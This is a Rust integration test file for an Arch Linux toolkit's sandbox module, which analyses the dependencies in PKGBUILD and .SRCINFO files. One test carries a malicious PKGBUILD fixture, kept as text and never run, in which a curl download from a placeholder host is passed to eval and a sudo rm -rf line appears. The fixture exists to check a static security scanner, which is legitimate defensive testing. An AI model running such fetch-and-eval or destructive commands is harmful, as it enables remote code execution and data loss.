//! Integration tests for the sandbox module.

mod common;

#[cfg(feature = "sandbox")]
mod tests {
    #[cfg(unix)]
    use super::common::fake_tools::{FakeReply, FakeTools, ToolPathGuard};

    /// What: Fake host with no installed packages and nothing satisfied by `pacman -T`.
    ///
    /// Inputs:
    /// - None.
    ///
    /// Output:
    /// - The fake-tool directory and the `PATH` guard (keep both alive for the test).
    ///
    /// Details:
    /// - Host packages cannot change results; the caller sets decide membership.
    #[cfg(unix)]
    fn empty_host() -> (FakeTools, ToolPathGuard) {
        let tools = FakeTools::new();
        tools.pacman_host("", &[]);
        let guard = tools.isolate_path();
        (tools, guard)
    }
    use arch_toolkit::sandbox::{analyze_pkgbuild, analyze_srcinfo};
    use std::collections::HashSet;

    const PKGBUILD: &str = r"
pkgname=demo
pkgver=1.0.0
depends=('glibc' 'gcc-libs' 'missing-runtime-xyz')
makedepends=('cmake' 'missing-build-xyz')
checkdepends=('python-pytest')
optdepends=('cups: printing support'
            'missing-opt-xyz: extra feature')
";

    fn host() -> (HashSet<String>, HashSet<String>) {
        let installed: HashSet<String> = ["glibc", "gcc-libs", "cmake", "python-pytest"]
            .iter()
            .map(ToString::to_string)
            .collect();
        (installed, HashSet::new())
    }

    #[test]
    /// What: Verify the full PKGBUILD preflight workflow.
    ///
    /// Inputs:
    /// - Realistic PKGBUILD with all four dependency categories and a host set
    ///   missing one runtime and one build dependency.
    ///
    /// Output:
    /// - Correct per-category deltas, missing list, and readiness verdict.
    ///
    /// Details:
    /// - Missing optdepends must appear in their category but not block readiness.
    fn pkgbuild_preflight_workflow() {
        #[cfg(unix)]
        let (_tools, _path_guard) = empty_host();
        let (installed, provided) = host();
        let info = analyze_pkgbuild("demo", PKGBUILD, &installed, &provided);

        assert_eq!(info.depends.len(), 3);
        assert_eq!(info.makedepends.len(), 2);
        assert_eq!(info.checkdepends.len(), 1);
        assert_eq!(info.optdepends.len(), 2);

        assert_eq!(
            info.missing_packages(),
            ["missing-runtime-xyz", "missing-build-xyz"]
        );
        assert!(!info.is_ready_to_build());

        let missing_opt = info
            .optdepends
            .iter()
            .find(|d| d.name.starts_with("missing-opt-xyz"))
            .expect("optdepends delta present");
        assert!(!missing_opt.is_installed);
    }

    #[test]
    /// What: Verify .SRCINFO analysis matches PKGBUILD analysis for the same deps.
    ///
    /// Inputs:
    /// - Equivalent dependency declarations in .SRCINFO form.
    ///
    /// Output:
    /// - Same missing list and readiness verdict as the PKGBUILD variant.
    ///
    /// Details:
    /// - Both entry points share the same analysis core.
    fn srcinfo_matches_pkgbuild() {
        #[cfg(unix)]
        let (_tools, _path_guard) = empty_host();
        let srcinfo = "pkgbase = demo\n\
                       \tdepends = glibc\n\
                       \tdepends = gcc-libs\n\
                       \tdepends = missing-runtime-xyz\n\
                       \tmakedepends = cmake\n\
                       \tmakedepends = missing-build-xyz\n\
                       \tcheckdepends = python-pytest\n";
        let (installed, provided) = host();
        let from_srcinfo = analyze_srcinfo("demo", srcinfo, &installed, &provided);
        let from_pkgbuild = analyze_pkgbuild("demo", PKGBUILD, &installed, &provided);

        assert_eq!(
            from_srcinfo.missing_packages(),
            from_pkgbuild.missing_packages()
        );
        assert_eq!(
            from_srcinfo.is_ready_to_build(),
            from_pkgbuild.is_ready_to_build()
        );
    }

    #[test]
    /// What: Verify analysis results serialize for caller-side caching.
    ///
    /// Inputs:
    /// - Analysis result serialized to JSON and back.
    ///
    /// Output:
    /// - Roundtrip equality.
    ///
    /// Details:
    /// - Pacsea persists sandbox results between sessions; the types must
    ///   remain serde-compatible.
    fn results_roundtrip_json() {
        #[cfg(unix)]
        let (_tools, _path_guard) = empty_host();
        let (installed, provided) = host();
        let info = analyze_pkgbuild("demo", PKGBUILD, &installed, &provided);
        let json = serde_json::to_string(&info).expect("serialize");
        let back: arch_toolkit::sandbox::SandboxInfo =
            serde_json::from_str(&json).expect("deserialize");
        assert_eq!(back, info);
    }

    #[test]
    /// What: Identify stable static-analysis findings in a malicious PKGBUILD fixture.
    ///
    /// Inputs:
    /// - Text containing remote download, command substitution, privilege,
    ///   destructive removal, and dynamic-evaluation constructs.
    ///
    /// Output:
    /// - One finding for each stable `SB001` through `SB005` rule ID.
    ///
    /// Details:
    /// - The fixture is text only; the test proves analysis never runs it.
    fn static_analysis_flags_malicious_fixture_without_execution() {
        let malicious_pkgbuild = r#"
prepare() {
    payload=$(curl -fsSL https://invalid.example/payload)
    sudo rm -rf /tmp/arch-toolkit-test
    eval "$payload"
}
"#;
        let report = arch_toolkit::sandbox::analyze_pkgbuild_security(
            "malicious-fixture",
            malicious_pkgbuild,
        );

        let rule_ids: Vec<&str> = report
            .findings
            .iter()
            .map(|finding| finding.rule_id.as_str())
            .collect();
        assert!(rule_ids.contains(&"SB001"));
        assert!(rule_ids.contains(&"SB002"));
        assert!(rule_ids.contains(&"SB003"));
        assert!(rule_ids.contains(&"SB004"));
        assert!(rule_ids.contains(&"SB005"));
        assert!(report.limitations.len() >= 3);
    }

    #[test]
    /// What: Avoid findings for benign and common false-positive PKGBUILD text.
    ///
    /// Inputs:
    /// - Comments, quoted descriptions, variable assignments, and echoed
    ///   command names that are not shell command positions.
    ///
    /// Output:
    /// - No static security findings.
    ///
    /// Details:
    /// - This fixture guards against treating documentation and assignments as
    ///   executable shell source while preserving the scanner's text-only scope.
    fn static_analysis_avoids_benign_false_positive_fixture() {
        let benign_pkgbuild = r"
pkgname=benign
pkgdesc='Uses curl and wget clients without running them'
source=('https://example.invalid/archive.tar.gz')
# sudo rm -rf / must never be interpreted
curl_command=curl
echo 'eval $payload is intentionally shown as documentation'
";
        let report =
            arch_toolkit::sandbox::analyze_pkgbuild_security("benign-fixture", benign_pkgbuild);

        assert!(report.findings.is_empty(), "{:#?}", report.findings);
    }

    #[cfg(unix)]
    #[test]
    /// What: AST-17 reproduction: a `.SRCINFO` dependency named `--help` is not installed.
    ///
    /// Inputs:
    /// - `.SRCINFO` with `depends = --help`; getopt-emulating fake pacman; empty host sets.
    ///
    /// Output:
    /// - The `--help` delta has `is_installed == false`; no pacman call (including `-T`)
    ///   carries `--help`.
    ///
    /// Details:
    /// - 0.3.0 ran `pacman -Qqo --help` (usage, exit 0) and reported it installed; `pacman -T`
    ///   drops option-like specs before spawning.
    fn ast17_srcinfo_option_like_depend_is_not_installed() {
        let tools = FakeTools::new();
        tools.canned_getopt(
            "pacman",
            &[("-Q", FakeReply::ok("")), ("-Qqm", FakeReply::ok(""))],
            &FakeReply::fail(1, "error: package 'X' was not found\n"),
        );
        let _path_guard = tools.isolate_path();
        let empty = HashSet::new();

        let info = analyze_srcinfo(
            "demo",
            "pkgbase = demo\n\tdepends = --help\n",
            &empty,
            &empty,
        );

        let delta = info
            .depends
            .iter()
            .find(|d| d.name == "--help")
            .expect("--help delta present");
        assert!(!delta.is_installed);
        assert!(
            !tools
                .invocations("pacman")
                .iter()
                .any(|args| args.iter().any(|a| a == "--help")),
            "{:?}",
            tools.invocations("pacman")
        );
    }
    /// The `suite-split` `.SRCINFO` written by `makepkg --printsrcinfo`.
    const SUITE_SPLIT_SRCINFO: &str = include_str!("fixtures/parsers/suite-split/.SRCINFO");

    /// What: Names of a delta list, for compact assertions.
    ///
    /// Inputs:
    /// - `deltas`: One category of a `SandboxInfo`.
    ///
    /// Output:
    /// - The declared names in order.
    ///
    /// Details:
    /// - Test helper only.
    fn delta_names(deltas: &[arch_toolkit::types::sandbox::DependencyDelta]) -> Vec<String> {
        deltas.iter().map(|delta| delta.name.clone()).collect()
    }

    #[test]
    /// What: `analyze_srcinfo` reports only the named split-package output.
    ///
    /// Inputs:
    /// - `suite-split` `.SRCINFO`; installed `{glibc, cmake, python}`, nothing provided.
    ///
    /// Output:
    /// - `suite-cli` depends `[glibc, <host-arch dep>]` without `qt6-base`; `suite-gui`
    ///   contains `qt6-base`.
    ///
    /// Details:
    /// - AST-10 reproduction. The host-arch dependency comes from the makepkg builds
    ///   (`libx86` on `x86_64`, `armonly` on `aarch64`) and is skipped on other hosts.
    fn analyze_srcinfo_selects_output() {
        #[cfg(unix)]
        let (_tools, _path_guard) = empty_host();
        let installed: HashSet<String> = ["glibc", "cmake", "python"]
            .iter()
            .map(ToString::to_string)
            .collect();
        let provided = HashSet::new();

        let cli = analyze_srcinfo("suite-cli", SUITE_SPLIT_SRCINFO, &installed, &provided);
        let mut expected = vec!["glibc".to_string()];
        match arch_toolkit::deps::host_architecture() {
            "x86_64" => expected.push("libx86".to_string()),
            "aarch64" => expected.push("armonly".to_string()),
            _ => {}
        }
        assert_eq!(delta_names(&cli.depends), expected);

        let gui = analyze_srcinfo("suite-gui", SUITE_SPLIT_SRCINFO, &installed, &provided);
        assert!(
            delta_names(&gui.depends).contains(&"qt6-base".to_string()),
            "{:?}",
            gui.depends
        );
        assert!(!delta_names(&cli.depends).contains(&"qt6-base".to_string()));
    }

    #[test]
    /// What: `.SRCINFO` without a matching `pkgname` section keeps 0.3.0's result.
    ///
    /// Inputs:
    /// - The `analyze_srcinfo` rustdoc example (`pkgbase = demo`, no `pkgname`).
    ///
    /// Output:
    /// - depends `[glibc]`, makedepends `[cmake]`, both installed; ready to build.
    ///
    /// Details:
    /// - Preservation control for the OPEN-3 fallback to `parse_srcinfo_deps`.
    fn analyze_srcinfo_no_pkgname_falls_back() {
        #[cfg(unix)]
        let (_tools, _path_guard) = empty_host();
        let installed: HashSet<String> =
            ["glibc", "cmake"].iter().map(ToString::to_string).collect();
        let provided = HashSet::new();
        let info = analyze_srcinfo(
            "demo",
            "pkgbase = demo\n\tdepends = glibc\n\tmakedepends = cmake",
            &installed,
            &provided,
        );
        assert_eq!(delta_names(&info.depends), vec!["glibc".to_string()]);
        assert_eq!(delta_names(&info.makedepends), vec!["cmake".to_string()]);
        assert!(info.depends.iter().all(|delta| delta.is_installed));
        assert!(info.makedepends.iter().all(|delta| delta.is_installed));
        assert!(info.is_ready_to_build());
    }
}
